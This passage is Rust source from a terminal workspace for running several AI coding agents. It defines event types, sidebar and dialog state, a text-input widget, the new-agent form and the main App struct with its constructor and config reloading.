use alacritty_terminal::event::WindowSize;
use alacritty_terminal::grid::{Dimensions, Scroll};
use alacritty_terminal::index::{Column, Line, Point, Side};
use alacritty_terminal::selection::{Selection, SelectionType};
use alacritty_terminal::term::TermMode;
use alacritty_terminal::vte::ansi::Rgb;
use crossterm::event::{KeyCode, KeyEvent, KeyEventKind, KeyModifiers, MouseButton, MouseEvent, MouseEventKind};
use ratatui::layout::Rect;
use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::mpsc::Sender;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use crate::agent::{Agent, Kind, Spawn, State};
use crate::config::Action;
use crate::folders::{Folders, Tab};
use crate::hooks::HookMsg;
use crate::input;
use crate::search::{self, Hit};
use crate::session::{Out, SessionEvent};
use crate::settings::{Picker, Row, Settings};
use crate::state::{self, Saved, SavedAgent};
use crate::theme::{Source as ThemeSource, Theme, ThemeWatcher};

pub(crate) mod checkout;

pub enum AppEvent {
    MissionChecked(Box<crate::mission::Checked>),
    SearchReady(std::sync::Weak<()>, Vec<Hit>, usize, bool),
    CheckoutReady(Box<Result<checkout::Outcome, String>>),
    PreviewReady,
    DeleteChecked(Arc<crate::project::delete::Plan>, Result<std::fs::File, String>),
    Key(KeyEvent),
    Mouse(MouseEvent),
    Paste(String),
    Resize,
    FocusGained,
    FocusLost,
    Output(u32),
    PtyWrite(u32, String),
    PtyWriteFn(u32, Arc<dyn Fn(WindowSize) -> String + Send + Sync>),
    /// A program asks a color (OSC 4, 10, 11, 12): its index, and the answer
    /// to write back for an RGB value.
    ColorRequest(u32, usize, Arc<dyn Fn(Rgb) -> String + Send + Sync>),
    Title(u32, String),
    Bell(u32),
    Exit(u32, Option<i32>),
    Clipboard(String),
    Hook(HookMsg),
    Git(u32, Option<String>, Option<(u32, u32, u32)>),
    /// A desktop notification was clicked: the agent it was about, if any.
    NotifyClicked(Option<u32>),
    /// A review's git step finished: the agent, the step, what came of it.
    Review(u32, crate::review::Op, crate::review::Outcome),
    /// An agent's context use changed (`None`: a fresh conversation, nothing yet).
    Context(u32, Option<crate::usage::Context>),
    /// An agent's tokens so far changed.
    Spend(u32, crate::usage::Spend),
    /// The live price list: read from the cache, fetched, or failed to be.
    Prices(crate::prices::Feed),
    /// Latest trix release check: read from the cache, fetched, or failed.
    Update(crate::update::Feed),
    /// This month's record of spend (`ledger.rs`), as it changed.
    Month(crate::ledger::Ym, crate::ledger::Month),
    /// The close dialog's look at the closing agents' worktrees came back:
    /// its token, and what was found.
    Offer(u64, Vec<crate::offer::Found>),
    /// The worktrees an exited agent's close left, looked at.
    Kept(Vec<crate::offer::Found>),
    /// The close dialog's `r` took its worktrees away, or didn't.
    Cleaned(Vec<Result<String, String>>),
    ProjectDeleted(Result<crate::project::delete::Report, String>),
    /// Attach / detach / control traffic; handled by the server loop.
    Session(SessionEvent),
}

#[derive(Clone, Copy, PartialEq, Eq)]
pub enum View {
    Focus,
    Grid,
}

/// How wide the sidebar is: alt+m steps through these.
#[derive(Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Debug)]
pub enum SidebarSize {
    /// Full cards: activity, sparkline, branch, diff.
    Wide,
    /// One line per agent: number, state, name.
    Narrow,
    /// Only each agent's number and state glyph.
    Icons,
}

impl SidebarSize {
    const ALL: [SidebarSize; 3] = [SidebarSize::Wide, SidebarSize::Narrow, SidebarSize::Icons];

    pub fn cycle(self, forward: bool) -> SidebarSize {
        let i = Self::ALL.iter().position(|&s| s == self).unwrap_or(0);
        let n = Self::ALL.len();
        Self::ALL[if forward { (i + 1) % n } else { (i + n - 1) % n }]
    }

    pub fn word(self) -> &'static str {
        match self {
            SidebarSize::Wide => "wide",
            SidebarSize::Narrow => "narrow",
            SidebarSize::Icons => "icons",
        }
    }
}

#[derive(Default, Clone)]
pub struct TextInput {
    pub text: String,
    pub cursor: usize, // in chars
}

impl TextInput {
    pub fn new(s: &str) -> Self {
        TextInput { text: s.into(), cursor: s.chars().count() }
    }
    fn byte(&self, ci: usize) -> usize {
        self.text.char_indices().nth(ci).map(|(b, _)| b).unwrap_or(self.text.len())
    }
    pub fn insert(&mut self, s: &str) {
        let b = self.byte(self.cursor);
        let clean: String = s.chars().filter(|c| !c.is_control()).collect();
        self.text.insert_str(b, &clean);
        self.cursor += clean.chars().count();
    }
    /// Returns true when the key was consumed.
    pub fn key(&mut self, k: &KeyEvent) -> bool {
        let ctrl = k.modifiers.contains(KeyModifiers::CONTROL);
        let len = self.text.chars().count();
        match k.code {
            KeyCode::Char('u') if ctrl => {
                let b = self.byte(self.cursor);
                self.text.drain(..b);
                self.cursor = 0;
            }
            KeyCode::Char('w') if ctrl => {
                let chars: Vec<char> = self.text.chars().collect();
                let mut i = self.cursor;
                while i > 0 && chars[i - 1] == ' ' {
                    i -= 1;
                }
                while i > 0 && chars[i - 1] != ' ' {
                    i -= 1;
                }
                let (a, b) = (self.byte(i), self.byte(self.cursor));
                self.text.drain(a..b);
                self.cursor = i;
            }
            KeyCode::Char('a') if ctrl => self.cursor = 0,
            KeyCode::Char('e') if ctrl => self.cursor = len,
            KeyCode::Char(c) if !ctrl => self.insert(&c.to_string()),
            KeyCode::Backspace if self.cursor > 0 => {
                let b = self.byte(self.cursor - 1);
                self.text.remove(b);
                self.cursor -= 1;
            }
            KeyCode::Delete if self.cursor < len => {
                let b = self.byte(self.cursor);
                self.text.remove(b);
            }
            KeyCode::Left => self.cursor = self.cursor.saturating_sub(1),
            KeyCode::Right => self.cursor = (self.cursor + 1).min(len),
            KeyCode::Home => self.cursor = 0,
            KeyCode::End => self.cursor = len,
            _ => return false,
        }
        true
    }
}

#[derive(Clone, Copy)]
pub enum DestinationChange {
    NameTaken,
    CheckoutChanged,
}

pub struct NewForm {
    pub kind: Kind,
    /// The kind row's main kinds (`[new] kinds`), as of opening.
    pub main: Vec<Kind>,
    /// "more ▸" is open: the row shows the kinds under it.
    pub more: bool,
    pub field: usize,
    /// The first field on screen when not all fit. Drawing keeps it, so the
    /// fields scroll only when the active one would leave the screen.
    pub top: std::cell::Cell<usize>,
    pub name: TextInput,
    pub name_touched: bool,
    pub dir: TextInput,
    /// What the Folder field offers under it: completions and proposals.
    pub folders: Folders,
    pub prompt: TextInput,
    pub worktree: bool,
    pub args: TextInput,
    pub error: Option<String>,
    /// You answered the trust dialog with "not this time".
    pub skip_setup: bool,
    /// Enter found no such folder and offered to make it: Enter again on
    /// the same path does. Any other key takes the offer back.
    pub create: Option<PathBuf>,
    preview: Option<Box<checkout::Preview>>,
    /// An automatic destination change needs a different key before Enter
    /// can launch. Traditional terminals report held Enter as fresh presses.
    pub review: Option<DestinationChange>,
}

/// A repository's `.trix.toml` wants to run things: yours to read first.
pub struct TrustAsk {
    /// The form that asked, to go back to.
    pub form: NewForm,
    pub repo: crate::worktree::RepoConfig,
    /// The active button. Starts off "trust", so enter alone can't.
    pub sel: usize,
}

pub const NEW_FIELDS: [&str; 6] = ["Agent", "Folder", "Name", "Prompt", "Worktree", "Args"];

impl NewForm {
    /// Handle folder navigation before the form. A completion or selection
    /// that fills the field takes the same path as a typed or pasted edit.
    fn folder_key(&mut self, k: &KeyEvent) -> Tab {
        match k.code {
            KeyCode::Down | KeyCode::Up if self.folders.step(k.code == KeyCode::Down) => Tab::Chose,
            KeyCode::Enter => self.folders.chosen().map_or(Tab::Next, |s| Tab::Fill(s.text.clone())),
            KeyCode::Tab => self.folders.tab(&self.dir.text),
            _ => Tab::Next,
        }
    }

    /// The kinds under "more ▸": every one not on the main row, so a kind
    /// trix adds later lands here until `[new] kinds` names it.
    pub fn more_kinds(&self) -> Vec<Kind> {
        Kind::ALL.into_iter().filter(|k| !self.main.contains(k)).collect()
    }

    /// ←→ on the kind row: the next kind along the main row and on through
    /// more's, round at the ends. Moving onto more opens it; moving off it
    /// folds it away.
    fn step(&mut self, forward: bool) {
        let all: Vec<Kind> = self.main.iter().copied().chain(self.more_kinds()).collect();
        self.kind = crate::settings::cycle(&all, &self.kind, forward);
        self.more = !self.main.contains(&self.kind);
    }

    /// A kind's letter picks it wherever it is, with no stop at more. One of
    /// more's shows in its place; an open more stays open for its own.
    fn pick(&mut self, kind: Kind) {
        self.kind = kind;
        self.more &= !self.main.contains(&kind);
    }

    /// What the kind row shows, left to right, with the kind each one is:
    /// the main kinds, then "more ▸", or in its place the kind chosen when
    /// it's one of more's (`opencode ▸`), so the choice is always in sight.
    /// With more open, its kinds instead.
    pub fn kind_row(&self) -> Vec<(String, Option<Kind>)> {
        let chip = |k: Kind| (k.label().to_string(), Some(k));
        if self.more {
            return self.more_kinds().into_iter().map(chip).collect();
        }
        let mut row: Vec<_> = self.main.iter().copied().map(chip).collect();
        if !self.main.contains(&self.kind) {
            row.push((format!("{} ▸", self.kind.label()), Some(self.kind)));
        } else if !self.more_kinds().is_empty() {
            row.push(("more ▸".into(), None));
        }
        row
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum BroadcastTarget {
    All,
    Waiting,
    /// Only the agents selected (alt+click, alt+x).
    Selected,
}

/// The alt+f search box.
#[derive(Default)]
pub struct Search {
    pub input: TextInput,
    pub hits: Vec<Hit>,
    pub sel: usize,
    /// How many agents have at least one hit.
    pub agents: usize,
    /// Some agent had more hits than are kept.
    pub capped: bool,
    /// Dropping this handle cancels the scan when the query changes or closes.
    pub pending: Option<Arc<()>>,
    pub jump_pending: bool,
}

pub enum Modal {
    Missions(Box<crate::mission::panel::Panel>),
    Preparing(String),
    CheckingDelete(Arc<crate::project::delete::Plan>),
    New(NewForm),
    Projects { items: Vec<(String, PathBuf, Option<usize>)>, sel: usize },
    DeleteProject { plan: crate::project::delete::Plan, input: TextInput },
    NewProject { base: PathBuf, fields: [TextInput; 2], field: usize },
    Search(Search),
    /// The destination of a Ctrl+click, including links with a different label.
    Link(String, usize),
    Broadcast(TextInput, BroadcastTarget),
    Rename(u32, TextInput),
    /// The last number in these four is the active button (`Buttons`).
    ConfirmClose(u32, usize),
    /// Close every selected agent: these, by id.
    ConfirmCloseMany(Vec<u32>, usize),
    ConfirmQuit(usize),
    /// A fresh server found a saved workspace: bring it back?
    Restore(usize),
    Help,
    Guide(std::cell::Cell<usize>),
    /// alt+$: what each model cost in a month (this one, or one before).
    Spend(SpendModal),
    Menu(Menu),
    /// alt+, or "settings" in the bottom bar.
    Settings(Settings),
    /// alt+v: an agent's diff, its notes, and the git steps after it.
    Review(Box<crate::review::Review>),
    /// A new worktree's repository has a `.trix.toml` you haven't trusted.
    TrustSetup(Box<TrustAsk>),
    /// A newer trix release is out: confirm running the upgrade in a new OS terminal.
    Update(Box<UpdateAsk>),
}

/// Confirmation dialog for updating trix in a separate OS terminal window.
pub struct UpdateAsk {
    pub current: String,
    pub latest: String,
    pub plan: crate::update::Plan,
    pub sel: usize,
}

/// alt+$: the month on screen, with historical months loaded once on open or
/// navigation rather than read from disk on every frame.
pub struct SpendModal {
    pub ym: crate::ledger::Ym,
    /// Loaded from disk for past months; `None` for the current month, which
    /// reads `App::month` live as the usage watcher updates it.
    pub month: Option<crate::ledger::Month>,
    /// The month before `ym`, loaded once for the comparison line.
    pub before: crate::ledger::Month,
}

impl SpendModal {
    pub fn open(ym: crate::ledger::Ym, current: crate::ledger::Ym) -> SpendModal {
        let dir = crate::ledger::dir();
        SpendModal::open_in(&dir, ym, current)
    }

    pub fn open_in(dir: &Path, ym: crate::ledger::Ym, current: crate::ledger::Ym) -> SpendModal {
        SpendModal {
            ym,
            month: (ym != current).then(|| crate::ledger::load(dir, ym)),
            before: crate::ledger::load(dir, ym.prev()),
        }
    }

    pub fn step_prev(&mut self, dir: &Path, current: crate::ledger::Ym) {
        let prev = self.ym.prev();
        let before = std::mem::take(&mut self.before);
        self.ym = prev;
        self.month = (prev != current).then_some(before);
        self.before = crate::ledger::load(dir, prev.prev());
    }

    pub fn step_next(&mut self, dir: &Path, current: crate::ledger::Ym) {
        if self.ym >= current {
            return;
        }
        let next = self.ym.next();
        let prev = self.month.take().unwrap_or_default();
        self.ym = next;
        self.before = prev;
        self.month = (next != current).then(|| crate::ledger::load(dir, next));
    }
}

/// One agent's menu: right-click it, or the menu key for the focused one.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct Menu {
    pub agent: u32,
    /// The cell it was opened from (a click); `None` centres it.
    pub at: Option<(u16, u16)>,
    /// The item highlighted, by what it is: the list can change under it
    /// (Restart comes when the agent exits).
    pub sel: MenuItem,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum MenuItem {
    Rename,
    /// Its diff, to review, commit and merge.
    Review,
    /// Another like it, in a worktree of its own (`App::clone_agent`).
    Clone,
    Restart,
    CopyPath,
    Close,
    /// Select it, or unselect it; in the menu of a selection, unselect all.
    Select,
}

impl MenuItem {
    pub fn label(self) -> &'static str {
        match self {
            MenuItem::Rename => "Rename",
            MenuItem::Review => "Review diff",
            MenuItem::Clone => "Clone",
            MenuItem::Restart => "Restart",
            MenuItem::CopyPath => "Copy folder path",
            MenuItem::Close => "Close",
            MenuItem::Select => "Select",
        }
    }

    /// The letter that picks it, underlined in its label.
    pub fn letter(self) -> char {
        match self {
            MenuItem::Rename => 'r',
            MenuItem::Review => 'v',
            MenuItem::Clone => 'l',
            MenuItem::Restart => 's',
            MenuItem::CopyPath => 'f',
            MenuItem::Close => 'c',
            MenuItem::Select => 'e',
        }
    }

    /// The workspace key that does the same, shown beside it.
    pub fn action(self) -> Option<Action> {
        match self {
            MenuItem::Rename => Some(Action::Rename),
            MenuItem::Review => Some(Action::Review),
            MenuItem::Clone => Some(Action::Clone),
            MenuItem::Close => Some(Action::Close),
            MenuItem::Select => Some(Action::Select),
            MenuItem::Restart | MenuItem::CopyPath => None,
        }
    }
}

/// At most this many agents are pinned to the top of the list at once.
pub const PIN_LIMIT: usize = 2;

/// Two clicks on one agent's card or title within this are a double-click.
const DOUBLE_CLICK: Duration = Duration::from_millis(450);

#[derive(Clone, Copy, PartialEq, Eq)]
pub enum ToastKind {
    Info,
    Good,
    Bad,
}

pub struct Toast {
    pub text: String,
    pub kind: ToastKind,
    pub at: Instant,
}

/// Screen regions from the last frame, for mouse hit-testing.
#[derive(Default)]
pub struct HitMap {
    pub area: Rect,
    pub cards: Vec<(Rect, u32)>,
    pub panes: Vec<(Rect, u32)>,
    /// Each pane's title row: its top border, where its name is.
    pub titles: Vec<(Rect, u32)>,
    /// Each pane's pin, on its title: click to pin it to the top.
    pub pins: Vec<(Rect, u32)>,
    pub new_button: Option<Rect>,
    /// The sidebar header's ✕: clears the selection.
    pub unselect: Option<Rect>,
    /// The top bar's update pill (`↑ vX.Y.Z` or `↻ restart`).
    pub update: Option<Rect>,
    /// The attention strip, and the agent it's about.
    pub strip: Option<(Rect, u32)>,
    /// An open menu: all of it, and the row of each item.
    pub menu: Option<Rect>,
    pub menu_items: Vec<(Rect, MenuItem)>,
    /// The bottom bar's hints, each a button for its action.
    pub hints: Vec<(Rect, Action)>,
    /// The bottom bar's esc while a dialog, menu or the settings are open:
    /// clicking it is pressing esc.
    pub esc: Option<Rect>,
    /// The settings: all of them, and each row (a setting, or a theme in
    /// the theme list) by its number.
    pub settings: Option<Rect>,
    pub settings_rows: Vec<(Rect, usize)>,
    /// What can be clicked in an open dialog.
    pub dialog: Vec<(Rect, DialogHit)>,
    /// Each card's diff count: click it to review that diff. Cards are
    /// drawn from `&App`, hence the cell.
    pub diffs: std::cell::RefCell<Vec<(Rect, u32)>>,
    /// The review's diff, and each line on screen, by number.
    pub review: Option<Rect>,
    pub review_rows: Vec<(Rect, usize)>,
}

/// Something in a dialog a click works.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum DialogHit {
    /// A button or a hint: clicking it is pressing this key.
    Key(KeyCode),
    /// A yes/no dialog's button, by its place in `Buttons`.
    Button(usize),
    /// One of Broadcast's targets.
    Target(BroadcastTarget),
    /// A field of the new-agent form, by number.
    Field(usize),
    /// A kind on the form's kind row; `None` is "more ▸".
    Kind(Option<Kind>),
    /// A search result, by number.
    Result(usize),
    /// A folder on the form's Folder list, by number.
    Folder(usize),
}

/// The buttons of the yes/no dialogs, left to right: the label, and the key
/// that presses it. The first is the one Enter presses when the dialog opens.
pub const CONFIRM_BUTTONS: [(&str, &str); 2] = [("y", "yes"), ("esc", "keep")];
/// The close dialog's, once its worktree turned out to be safe to remove.
pub const CLOSE_REMOVE_BUTTONS: [(&str, &str); 3] = [("y", "yes"), ("r", "and remove the worktree"), ("esc", "keep")];

/// The close dialog's look at the worktrees its agents leave behind.
pub struct CloseCheck {
    pub token: u64,
    /// `None`: still looking ("checking its worktree…", and no `r`).
    pub found: Option<Vec<crate::offer::Found>>,
}

impl CloseCheck {
    pub fn removable(&self) -> bool {
        self.found.as_ref().is_some_and(|f| f.iter().any(crate::offer::Found::removable))
    }
}

/// Who else uses a worktree, to be asked on another thread.
pub type Users = Box<dyn FnOnce() -> Vec<String> + Send>;

/// A worktree closing agents leave, and who else in this session is in it
/// or would come back to it.
struct Left {
    tree: PathBuf,
    here: Vec<String>,
    offered: Vec<String>,
}
pub const RESTORE_BUTTONS: [(&str, &str); 3] = [("y", "restore"), ("n", "start fresh"), ("esc", "later")];
pub const TRUST_BUTTONS: [(&str, &str); 3] = [("y", "trust and run"), ("n", "not this time"), ("esc", "back")];
pub const UPDATE_BUTTONS: [(&str, &str); 3] = [("y", "update"), ("s", "skip this version"), ("esc", "later")];
pub const LINK_BUTTONS: [(&str, &str); 3] = [("o", "open"), ("c", "copy"), ("esc", "cancel")];

struct Drag {
    agent: u32,
    origin: Rect,
    moved: bool,
}

pub struct App {
    checkouts: checkout::Queue,
    pub missions: crate::mission::Board,
    /// A search the typing outran, and when it's due (see `search_changed`).
    pub search_due: Option<Instant>,
    pub resize_pending: bool,
    /// The times on screen at the last `slow_tick` (`ui::times_shown`).
    times_shown: String,
    /// The last workspace that failed to save, and when.
    save_failed: Option<(Saved, Instant)>,
    last_search: Option<Instant>,
    pub agents: Vec<Agent>,
    pub(crate) specs: HashMap<u32, Spawn>,
    pub focus: usize,
    pub view: View,
    pub sidebar: bool,
    /// alt+m: a narrow sidebar, one line per agent.
    pub sidebar_mini: bool,
    /// alt+m again, from narrow: only each agent's number and state glyph.
    /// Only means something with `sidebar_mini`.
    pub sidebar_icons: bool,
    /// The sidebar size the last draw showed (`None`: hidden), which a
    /// narrow window can make smaller than the one chosen, and the width
    /// it had to fit in (0 before the first draw). alt+m cycles from it.
    pub sidebar_drawn: Option<SidebarSize>,
    pub sidebar_room: u16,
    /// alt+c: one-line cards, so more fit. Otherwise cards keep their size
    /// and the list scrolls.
    pub sidebar_compact: bool,
    /// The first card the sidebar shows; it follows the focus.
    pub sidebar_scroll: usize,
    /// alt+click or alt+x: the agents picked to act on together, by id, in
    /// the order picked. While there are any, close, the grid, broadcast and
    /// the menu act on them. Not saved: a selection is for now.
    pub selected: Vec<u32>,
    pub modal: Option<Modal>,
    pub theme: Theme,
    theme_watch: ThemeWatcher,
    pub theme_source: ThemeSource,
    /// The theme in Claude's settings overlay now (`None`: the user's own).
    claude_theme: Option<&'static str>,
    /// The theme to go back to while the settings try one on.
    theme_preview: Option<(Theme, ThemeSource)>,
    /// Where the settings write: `config.toml`, and trix's own `colors.toml`.
    pub config_path: PathBuf,
    pub theme_path: PathBuf,
    tx: Sender<AppEvent>,
    socket: PathBuf,
    integrations: crate::hooks::Integrations,
    exe: PathBuf,
    /// The binary this server runs, symlinks resolved, and the file that was
    /// there when it started: an upgrade replaces or removes it, and the
    /// server keeps running the old one (`trix ls` says so).
    binary: (PathBuf, Option<FileId>),
    /// Agents get a holder process of their own for their PTY (`holder`),
    /// so they outlive this server. The server turns it on; tests don't.
    pub holders: bool,
    pub term_focused: bool,
    /// The attached `trix` process, whose terminal window a click on a
    /// notification brings up. None while detached.
    pub client_pid: Option<u32>,
    /// Notifications waiting for a click, and what each is about, oldest
    /// first. At most `MAX_NOTICES`.
    notices: Vec<(About, crate::platform::Notice)>,
    next_id: u32,
    pub toast: Option<Toast>,
    pub hits: HitMap,
    pub quit: bool,
    /// alt+d: let the client go, keep everything running.
    pub detach: bool,
    pub switch_project: Option<String>,
    pub delete_self: Option<(Arc<crate::project::delete::Plan>, std::fs::File)>,
    pub dirty: bool,
    pub started: Instant,
    /// When someone was last here and something last happened, in
    /// wall-clock time: `trix ls`'s "detached 27h · idle 27h".
    pub clock: crate::idle::Clock,
    pub start_dir: PathBuf,
    drag: Option<Drag>,
    git_targets: Arc<Mutex<GitTargets>>,
    usage_targets: crate::usage::Targets,
    /// What agents closed since this server started had spent.
    closed_spend: crate::usage::Spend,
    /// How near the workspace's budget it was last told to be.
    budget_level: u8,
    /// This month's spend, every session's, as recorded (`ledger.rs`).
    pub month: (crate::ledger::Ym, crate::ledger::Month),
    /// How near the monthly budget it was last told to be.
    month_level: u8,
    /// The live price list, and the fetcher's settings (the config's).
    pub price_feed: crate::prices::Feed,
    price_settings: Arc<Mutex<crate::prices::Settings>>,
    /// Latest trix release check, its config setting, and any version skipped by the user.
    pub update_feed: crate::update::Feed,
    update_settings: Arc<Mutex<crate::update::Settings>>,
    pub skipped_update: Option<String>,
    pub update_launched: Option<String>,
    pub last_title: String,
    pub pane_size: (u16, u16),
    /// Read-only terminals watching (`trix view`).
    pub viewers: usize,
    /// Told the human once that Codex isn't sending its hooks.
    codex_hint: bool,
    /// The attached client's terminal (title, bell, clipboard passthrough).
    out: Out,
    /// Saved workspace awaiting the human's restore / start-fresh answer.
    /// Kept in every save until then, so detaching first loses nothing.
    pub pending_restore: Option<Saved>,
    /// Saved agents skipped during restore (folder missing or failed to start),
    /// kept in snapshots so the next save doesn't forget them before their
    /// folder comes back.
    unrestored: Vec<SavedAgent>,
    /// While a close dialog is open: what its agents' worktrees came to.
    pub close_check: Option<CloseCheck>,
    next_check: u64,
    /// Set by the last draw: the open dialog had no room for the line that
    /// shows what a key would do (Broadcast's message, Rename's name, the y of
    /// a confirm). Its Enter and y then do nothing rather than act unseen.
    pub dialog_hidden: std::cell::Cell<bool>,
    last_saved: Option<Saved>,
    last_completion_sound: Option<Instant>,
    /// Restored custom commands, shown exited until the human starts them.
    parked: HashSet<u32>,
    /// `trix wait`s still waiting.
    pub waiters: Vec<crate::control::Waiter>,
    /// `trix events` subscribers, and what they last heard about each agent.
    pub subscribers: Vec<crate::events::Subscriber>,
    pub published: HashMap<u32, crate::events::Published>,
    /// `~/.config/trix/config.toml`, and the write it was read from.
    pub config: crate::config::Config,
    config_stamp: Option<crate::config::Stamp>,
    /// The file had a mistake when it was last read.
    config_failed: bool,
    last_needs_you_sound: Option<Instant>,
    /// The last left click on a card or title: when, which agent, which row.
    last_click: Option<(Instant, u32, u16)>,
    /// The attention strip on screen: whose, and since when (its drop-in).
    pub strip: Option<(u32, Instant)>,
}

impl App {
    pub fn new(tx: Sender<AppEvent>, socket: PathBuf, integrations: crate::hooks::Integrations, exe: PathBuf, out: Out) -> App {
        let mut theme_watch = ThemeWatcher::new();
        let (theme, theme_source) = theme_watch.poll().unwrap_or((Theme::default(), ThemeSource::Builtin));
        let git_targets = Arc::new(Mutex::new(GitTargets::default()));
        spawn_git_watcher(git_targets.clone(), tx.clone());
        let usage_targets = crate::usage::Targets::default();
        crate::usage::spawn_watcher(usage_targets.clone(), tx.clone());
        let prefs = state::load_prefs();
        // Tests never read the developer's own config.
        let (loaded, config_stamp) = if cfg!(test) { (Ok(Default::default()), None) } else { (crate::config::load(), crate::config::stamp()) };
        let (config, config_error) = match loaded {
            Ok(c) => (c, None),
            Err(e) => (crate::config::Config::default(), Some(e)),
        };
        // Tests share one process: none may change every other's terminals.
        if !cfg!(test) {
            crate::agent::set_scrollback(config.ui.scrollback);
        }
        // A test's settings go to a folder of its own.
        let (config_path, theme_path) = if cfg!(test) {
            let dir = test_dir();
            (dir.join("config.toml"), dir.join("colors.toml"))
        } else {
            (crate::config::path(), crate::theme::own_path())
        };
        let price_settings = Arc::new(Mutex::new(crate::prices::Settings { enabled: config.cost.live_prices, url: config.cost.prices_url.clone() }));
        let update_settings = Arc::new(Mutex::new(crate::update::Settings { enabled: config.workspace.check_updates }));
        // Tests never go online, nor read the developer's cached prices/updates.
        if !cfg!(test) {
            crate::prices::spawn_fetcher(price_settings.clone(), tx.clone());
            crate::update::spawn_checker(update_settings.clone(), exe.clone(), tx.clone());
        }
        let mut app = App {
            agents: Vec::new(),
            specs: HashMap::new(),
            focus: 0,
            view: View::Focus,
            sidebar: true,
            sidebar_mini: prefs.sidebar_mini,
            sidebar_icons: prefs.sidebar_icons,
            sidebar_drawn: None,
            sidebar_room: 0,
            sidebar_compact: prefs.sidebar_compact,
            sidebar_scroll: 0,
            selected: Vec::new(),
            modal: None,
            theme,
            theme_watch,
            theme_source,
            claude_theme: None,
            theme_preview: None,
            config_path,
            theme_path,
            tx,
            socket,
            integrations,
            binary: {
                let path = std::fs::canonicalize(&exe).unwrap_or_else(|_| exe.clone());
                let id = FileId::of(&path);
                (path, id)
            },
            exe,
            holders: false,
            term_focused: true,
            client_pid: None,
            notices: Vec::new(),
            next_id: 1,
            toast: None,
            hits: HitMap { area: Rect::new(0, 0, 80, 24), ..Default::default() },
            quit: false,
            detach: false,
            switch_project: None,
            checkouts: checkout::Queue::default(),
            missions: crate::mission::Board::default(),
            delete_self: None,
            dirty: true,
            search_due: None,
            resize_pending: false,
            last_search: None,
            times_shown: String::new(),
            save_failed: None,
            started: Instant::now(),
            clock: crate::idle::Clock::new(std::time::SystemTime::now()),
            start_dir: std::env::current_dir().unwrap_or_else(|_| PathBuf::from("/")),
            drag: None,
            git_targets,
            usage_targets,
            closed_spend: Default::default(),
            budget_level: 0,
            month: (crate::ledger::Ym::now(), Default::default()),
            month_level: 0,
            price_feed: Default::default(),
            price_settings,
            update_feed: Default::default(),
            update_settings,
            skipped_update: prefs.skipped_update,
            update_launched: None,
            last_title: String::new(),
            pane_size: (80, 24),
            viewers: 0,
            codex_hint: false,
            out,
            pending_restore: state::load(),
            unrestored: Vec::new(),
            close_check: None,
            next_check: 0,
            dialog_hidden: std::cell::Cell::new(false),
            last_saved: None,
            last_completion_sound: None,
            parked: HashSet::new(),
            waiters: Vec::new(),
            subscribers: Vec::new(),
            published: HashMap::new(),
            config,
            config_stamp,
            config_failed: config_error.is_some(),
            last_needs_you_sound: None,
            last_click: None,
            strip: None,
        };
        if let Some(e) = config_error {
            app.toast(format!("config: {e} — using the defaults (`trix config` checks it)"), ToastKind::Bad);
        }
        app.sync_agent_themes();
        app
    }

    /// The panes are in the theme's colors: it's trix's own, and the config
    /// doesn't leave the panes to the terminal (`[theme] panes = false`).
    pub fn paints_panes(&self) -> bool {
        self.theme_source.paints_panes() && self.config.theme.panes
    }

    /// Color `index` of agent `i`'s terminal, for a program that asks: one
    /// it set itself, else the theme's when the panes are in it. `None`
    /// leaves the question unanswered, as a terminal that won't say.
    pub(crate) fn pane_color(&self, i: usize, index: usize) -> Option<Rgb> {
        let set = self.agents[i].term.lock().colors()[index];
        // trix paints them, or Omarchy themes the terminal.
        let knows = self.paints_panes() || self.theme_source == ThemeSource::Omarchy;
        let theme = || knows.then(|| self.theme.terminal_color(index)).flatten();
        set.or_else(|| theme().map(|(r, g, b)| Rgb { r, g, b }))
    }

    /// Keep what agents are started with in step with trix's theme. With a
    /// theme of its own, Grok and OpenCode are asked for their themes that
    /// take the terminal's colors, which trix paints from it, and the theme
    /// in Claude's settings overlay follows (see `theme::claude_theme`).
    /// Agents read these as they start, so one started or restarted from
    /// now on gets them; running ones keep theirs.
    fn sync_agent_themes(&mut self) {
        self.integrations.themed = self.paints_panes();
        let want = crate::theme::claude_theme(self.paints_panes(), &self.theme);
        if want == self.claude_theme {
            return;
        }
        if let Some(path) = &self.integrations.claude_settings
            && crate::hooks::write_claude_settings_to(path, &self.exe, want).is_ok()
        {
            self.claude_theme = want;
        }
    }

    /// The config file changed: use it, or say why not and keep the old one.
    fn reload_config(&mut self) {
        let stamp = crate::config::stamp();
        if stamp == self.config_stamp || cfg!(test) {
            return;
        }
        self.config_stamp = stamp;
        self.apply_config(crate::config::load());
    }

    fn apply_config(&mut self, loaded: Result<crate::config::Config, String>) {
        let failed = std::mem::replace(&mut self.config_failed, loaded.is_err());
        match loaded {
            // A fix that lands back on the settings in use still deserves a word.
            Ok(c) if c == self.config => {
                if failed {
                    self.toast("config OK again", ToastKind::Good);
                }
            }
            Ok(c) => {
                let scrollback = (c.ui.scrollback != self.config.ui.scrollback).then_some(c.ui.scrollback);
                self.config = c;
                if let Some(lines) = scrollback {
                    self.set_scrollback(lines);
                }
                self.sync_agent_themes();
                *self.price_settings.lock().unwrap() = crate::prices::Settings { enabled: self.config.cost.live_prices, url: self.config.cost.prices_url.clone() };
                *self.update_settings.lock().unwrap() = crate::update::Settings { enabled: self.config.workspace.check_updates };
                // A budget the new settings put spend past says so, with the reload.
                match self.check_budgets() {
                    Some(said) => self.toast(format!("config reloaded · {said}"), self.toast.as_ref().map_or(ToastKind::Info, |t| t.kind)),
                    None => self.toast("config reloaded", ToastKind::Good),
                }
            }
            Err(e) => self.toast(format!("config: {e} — kept the previous settings"), ToastKind::Bad),
        }
        self.dirty = true;
    }

    /// Every pane keeps `lines` of scrollback from now on, those open now
    /// and those to come (`[ui] scrollback`).
    fn set_scrollback(&mut self, lines: usize) {
        if !cfg!(test) {
            crate::agent::set_scrollback(lines);
        }
        for a in &self.agents {
            a.set_scrollback(lines);
        }
    }

    /// The key for an action, as the help shows it. Unbound: "—".
    pub fn key(&self, a: crate::config::Action) -> String {
        self.config.keys.label(a).unwrap_or_else(|| "—".into())
    }

